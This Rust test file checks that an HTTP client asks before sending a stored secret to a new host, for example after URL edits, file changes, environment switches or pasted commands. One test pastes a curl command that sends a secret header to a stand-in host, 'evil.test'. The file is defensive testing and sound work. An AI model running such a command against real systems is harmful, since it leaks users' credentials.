//! One test for each way a stored secret could leave without an answer, and for a file read.

use std::path::PathBuf;

use slint::platform::{Key, WindowEvent};
use slint::{ComponentHandle, Model, SharedString};
use tt_http::model::{Collection, Environment, FORMAT, Request, Row, Variable, VariableValue};
use tt_http::store::local::{SecretName, Source};
use tt_http::store::trust::CollectionKey;
use tt_http::store::{CollectionDir, Expected, FileModel, RelPath};

use super::desktop::{Clip, Reply};
use crate::jobs::fake::Answer;
use crate::module::tests::Setup;
use crate::request::empty_request;

pub(super) const SECRET: &str = "hunter2";
pub(super) const GOOD: &str = "http://good.test";
pub(super) const EVIL: &str = "http://evil.test";
pub(super) const ASKS: &str = "Send a secret to a new host?";

pub(super) fn plain(name: &str, value: &str) -> Variable {
    Variable {
        name: name.to_owned(),
        value: VariableValue::Plain(value.to_owned()),
    }
}

pub(super) fn secret(name: &str) -> Variable {
    Variable {
        name: name.to_owned(),
        value: VariableValue::Secret,
    }
}

pub(super) fn rel(path: &str) -> RelPath {
    RelPath::parse(path).expect("a path")
}

/// Writes a file of the collection, new or not.
pub(super) fn put<M: FileModel>(dir: &CollectionDir, file: &RelPath, model: &M) {
    if dir.root().join(file.to_string()).exists() {
        dir.save(file, model, Expected::Overwrite).expect("saved");
    } else {
        dir.save_again(file, model).expect("written");
    }
}

pub(super) struct Shop {
    pub(super) setup: Setup,
    pub(super) dir: CollectionDir,
    _folder: tempfile::TempDir,
}

impl Shop {
    /// A collection with `{{base}}`, the secret `{{key}}` and one request that sends both.
    pub(super) fn new() -> Self {
        let folder = tempfile::tempdir().expect("folder");
        let dir = CollectionDir::create(
            folder.path(),
            "Shop",
            [7; 16],
            tt_win::atomic_file::move_new,
        )
        .expect("a collection");
        let mut shop = Self {
            setup: Setup::opened(),
            dir,
            _folder: folder,
        };
        shop.collection(|c| c.variables = vec![plain("base", GOOD), secret("key")]);
        shop.write_request("get.toml", "{{base}}/x");
        shop.keep(SecretName::CollectionVariable("key".to_owned()));
        shop.open();
        shop
    }

    pub(super) fn key(&self) -> CollectionKey {
        let file = self.dir.read::<Collection>(&rel("collection.toml"));
        let id = file.expect("collection").model.id;
        CollectionKey::new(&id, self.dir.root()).expect("an id")
    }

    pub(super) fn keep(&self, name: SecretName) {
        let key = self.key();
        self.setup.window(|w| {
            let inner = w.inner();
            let mut held = inner.local.lock();
            held.secrets.set(&key, name, SECRET, true, Source::Typed);
        });
    }

    pub(super) fn collection(&mut self, change: impl FnOnce(&mut Collection)) {
        let file = rel("collection.toml");
        let mut model = self.dir.read::<Collection>(&file).expect("read").model;
        change(&mut model);
        self.dir
            .save(&file, &model, Expected::Overwrite)
            .expect("saved");
    }

    pub(super) fn write_request(&self, file: &str, url: &str) {
        let request = Request {
            name: "Get".to_owned(),
            url: url.to_owned(),
            headers: vec![Row {
                name: "X-Key".to_owned(),
                value: "{{key}}".to_owned(),
                enabled: true,
            }],
            ..empty_request()
        };
        put(&self.dir, &rel(file), &request);
    }

    pub(super) fn environment(&self, stem: &str, variables: Vec<Variable>) {
        std::fs::create_dir_all(self.dir.root().join("environments")).expect("folder");
        let model = Environment {
            format: FORMAT,
            name: stem.to_owned(),
            variables,
        };
        put(
            &self.dir,
            &rel(&format!("environments/{stem}.toml")),
            &model,
        );
    }

    pub(super) fn open(&self) {
        self.setup.act("open-collection", 0);
        let token = *self.setup.desktop.picks.borrow().last().expect("a dialog");
        self.setup.reply(Reply::Picked {
            token,
            path: Some(PathBuf::from(self.dir.root())),
        });
        self.click("Get");
    }

    pub(super) fn row(&self, name: &str) -> Option<usize> {
        self.setup
            .data(|d| d.get_tree().iter().position(|row| row.name == name))
    }

    pub(super) fn click(&self, name: &str) {
        if self.row(name).is_none() {
            self.setup.act("tree-click", 0);
        }
        let row = self.row(name).expect("a row");
        self.setup
            .act("tree-double", i32::try_from(row).expect("small"));
    }

    /// Reads the files again, as when the window gets the keyboard back.
    pub(super) fn refocus(&self) {
        self.setup.act("focused", 0);
    }

    pub(super) fn send(&self) {
        self.setup.act("send", 0);
    }

    pub(super) fn waiting(&self) -> usize {
        self.setup.desktop.requests.borrow().len()
    }

    pub(super) fn title(&self) -> String {
        match self.setup.data(|d| d.get_dialog()) {
            5 => self.setup.data(|d| d.get_q_title()).into(),
            _ => String::new(),
        }
    }

    /// Sends the request once as written, which ties the typed secret to the good host.
    pub(super) fn bind(&self) {
        self.setup.desktop.script.push(Answer::ok(200, &[], "ok"));
        self.send();
        assert_eq!(
            self.title(),
            "",
            "a secret typed here goes without a question"
        );
        assert_eq!(self.waiting(), 1);
        self.setup.answer();
        assert!(self.sent_secret(0));
    }

    pub(super) fn sent_secret(&self, at: usize) -> bool {
        let asked = self.setup.desktop.script.asked.lock().expect("asked");
        let request = &asked[at];
        request.url.contains(SECRET) || request.headers.iter().any(|(_, v)| v.contains(SECRET))
    }

    pub(super) fn assert_asks(&self) {
        self.send();
        assert_eq!(self.title(), ASKS);
        assert_eq!(self.waiting(), 0, "nothing leaves before the answer");
    }
}

#[test]
fn a_new_host_typed_in_the_url_is_asked_about_and_esc_sends_nothing() {
    let shop = Shop::new();
    shop.bind();
    shop.setup.edit("url", &format!("{EVIL}/x"));
    shop.assert_asks();
    shop.setup.act("question", -1);
    assert_eq!(shop.title(), "");
    assert_eq!(shop.waiting(), 0);
}

#[test]
fn enter_pressed_by_habit_grants_nothing() {
    let shop = Shop::new();
    shop.bind();
    shop.setup.edit("url", &format!("{EVIL}/x"));
    shop.assert_asks();
    let enter = SharedString::from(Key::Return);
    let window = shop.setup.ui();
    window.window().dispatch_event(WindowEvent::KeyPressed {
        text: enter.clone(),
    });
    window
        .window()
        .dispatch_event(WindowEvent::KeyReleased { text: enter });
    shop.setup.settle();
    assert_eq!(shop.title(), "", "the focused button answered");
    assert_eq!(shop.waiting(), 0);
    shop.assert_asks();
}

#[test]
fn send_once_is_not_remembered_and_always_is() {
    let shop = Shop::new();
    shop.bind();
    shop.setup.edit("url", &format!("{EVIL}/x"));
    for button in [1, 0] {
        shop.assert_asks();
        shop.setup.desktop.script.push(Answer::ok(200, &[], "ok"));
        shop.setup.act("question", button);
        assert_eq!(shop.waiting(), 1);
        shop.setup.answer();
    }
    shop.send();
    assert_eq!(shop.title(), "");
    assert_eq!(shop.waiting(), 1);
}

#[test]
fn a_variable_changed_in_the_file_is_a_new_host() {
    let mut shop = Shop::new();
    shop.bind();
    shop.collection(|c| c.variables = vec![plain("base", EVIL), secret("key")]);
    shop.refocus();
    shop.assert_asks();
}

#[test]
fn an_edited_request_file_is_a_new_host() {
    let shop = Shop::new();
    shop.bind();
    shop.write_request("get.toml", &format!("{EVIL}/from-a-pull"));
    shop.refocus();
    shop.assert_asks();
}

#[test]
fn another_environment_is_a_new_host() {
    let shop = Shop::new();
    shop.environment("other", vec![plain("base", EVIL)]);
    shop.bind();
    shop.refocus();
    shop.setup.act("env-choose", 0);
    shop.assert_asks();
}

#[test]
fn a_pasted_command_cannot_take_a_stored_secret_elsewhere() {
    let shop = Shop::new();
    shop.bind();
    let paste = |command: String| {
        shop.setup
            .data(|d| d.invoke_paste_requested("url".into(), "".into(), 0, 0));
        let token = *shop.setup.desktop.reads.borrow().last().expect("a read");
        shop.setup.reply(Reply::Clipboard {
            token,
            clip: Clip::Text(command),
        });
    };
    // a global is visible from any tab, the one a command opens included
    shop.setup.window(|w| {
        let inner = w.inner();
        let mut held = inner.local.lock();
        let globals = CollectionKey::globals();
        let name = SecretName::Global("everywhere".to_owned());
        held.secrets
            .set(&globals, name, SECRET, true, Source::Typed);
    });
    paste(format!("curl {EVIL}/y -H 'X-Key: {{{{everywhere}}}}'"));
    shop.assert_asks();
    shop.setup.act("question", -1);
    // the collection's own secret is out of the new tab's reach
    paste(format!("curl {EVIL}/y -H 'X-Key: {{{{key}}}}'"));
    shop.send();
    assert_eq!(shop.title(), "Send with a missing value?");
    assert_eq!(shop.waiting(), 0);
}

#[test]
fn a_renamed_environment_keeps_its_secret_and_the_secret_keeps_its_host() {
    let shop = Shop::new();
    shop.collection_without_key();
    shop.environment("local", vec![secret("key")]);
    shop.keep(SecretName::EnvironmentVariable {
        environment: "local".to_owned(),
        name: "key".to_owned(),
    });
    shop.refocus();
    shop.setup.act("env-choose", 0);
    shop.bind();
    shop.setup.act("environments", 0);
    shop.setup.act("env-rename", 0);
    shop.setup.edit("form-name", "dev");
    shop.setup.act("form-ok", 0);
    assert!(shop.dir.root().join("environments/dev.toml").is_file());
    shop.setup.act("environments", 0);
    // still chosen, still holding the value, still tied to the first host
    shop.setup.desktop.script.push(Answer::ok(200, &[], "ok"));
    shop.send();
    assert_eq!(shop.title(), "");
    shop.setup.answer();
    assert!(shop.sent_secret(1));
    shop.setup.edit("url", &format!("{EVIL}/x"));
    shop.assert_asks();
}

#[test]
fn an_environment_that_comes_back_after_a_delete_keeps_its_bound_host() {
    let shop = Shop::new();
    shop.collection_without_key();
    shop.environment("local", vec![secret("key")]);
    shop.keep(SecretName::EnvironmentVariable {
        environment: "local".to_owned(),
        name: "key".to_owned(),
    });
    shop.refocus();
    shop.setup.act("env-choose", 0);
    shop.bind();
    shop.setup.act("environments", 0);
    shop.setup.act("env-delete", 0);
    shop.setup.act("question", 0);
    // a file of the same name comes back, from somewhere else: the value is still kept here
    // for a restore, and so is the only host it may go to
    shop.environment("local", vec![secret("key"), plain("base", EVIL)]);
    shop.refocus();
    shop.setup.act("env-choose", 0);
    shop.assert_asks();
}

impl Shop {
    fn collection_without_key(&self) {
        let file = rel("collection.toml");
        let mut model = self.dir.read::<Collection>(&file).expect("read").model;
        model.variables = vec![plain("base", GOOD)];
        self.dir
            .save(&file, &model, Expected::Overwrite)
            .expect("saved");
    }
}
